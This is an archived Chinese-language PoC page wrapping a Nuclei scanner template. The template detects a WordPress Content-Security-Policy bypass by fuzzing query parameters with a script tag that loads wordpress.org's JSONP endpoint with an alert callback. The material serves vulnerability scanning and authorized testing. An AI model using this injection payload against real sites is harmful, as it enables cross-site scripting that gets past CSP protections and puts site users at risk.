---
title: 'wordpress-csp-bypass: Content-Security-Policy Bypass - WordPress'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: wordpress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wordpress-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/gLvM_GvACnymF-IbyL0p_hwjXo7A7_Icvl1aiQFX--W22mC757JWgLYZwbp2dij3xsZbXMxPZ_z-KCQKt8AuIzUbRAxIiwAKSxLjFDhuf0jbtQ
references:
- https://octagon.net/blog/2022/05/29/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution
- https://pwn.ai/blog/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution
- https://latesthackingnews.com/2022/06/06/researcher-discloses-a-wordpress-csp-bypass-publicly-after-not-hearing-from-the-publishers/
- https://portswigger.net/daily-swig/researcher-goes-public-with-wordpress-csp-bypass-hack
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://treadlightly.ca/tech-talk/content-security-policies-and-wordpress/
- https://jetpack.com/resources/wordpress-content-security-policy/
---

# wordpress-csp-bypass: Content-Security-Policy Bypass - WordPress

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gLvM_GvACnymF-IbyL0p_hwjXo7A7_Icvl1aiQFX--W22mC757JWgLYZwbp2dij3xsZbXMxPZ_z-KCQKt8AuIzUbRAxIiwAKSxLjFDhuf0jbtQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wordpress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: wordpress-csp-bypass

info:
  name: Content-Security-Policy Bypass - WordPress
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,wordpress,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "wordpress.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: wordpress_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://wordpress.org/wp-json/wp/v2/posts/?_jsonp=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "wordpress_csp_xss == true"
# digest: 490a00463044022037003527089671e6cf97575c58a5b3a244c5d879a66b6f65c14f5a2f2a3a662802203dfac4cb260a3a4f067df5b744527e8741208c75ce616f16f19d4dd5d8dcad6a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-csp-bypass-content-security-policy-bypass-wordpress.yaml`](../../pocs/2025/2025_wordpress-csp-bypass-content-security-policy-bypass-wordpress.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wordpress-csp-bypass.yaml
- https://octagon.net/blog/2022/05/29/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution
- https://pwn.ai/blog/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution
- https://latesthackingnews.com/2022/06/06/researcher-discloses-a-wordpress-csp-bypass-publicly-after-not-hearing-from-the-publishers/
- https://portswigger.net/daily-swig/researcher-goes-public-with-wordpress-csp-bypass-hack
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://treadlightly.ca/tech-talk/content-security-policies-and-wordpress/
- https://jetpack.com/resources/wordpress-content-security-policy/
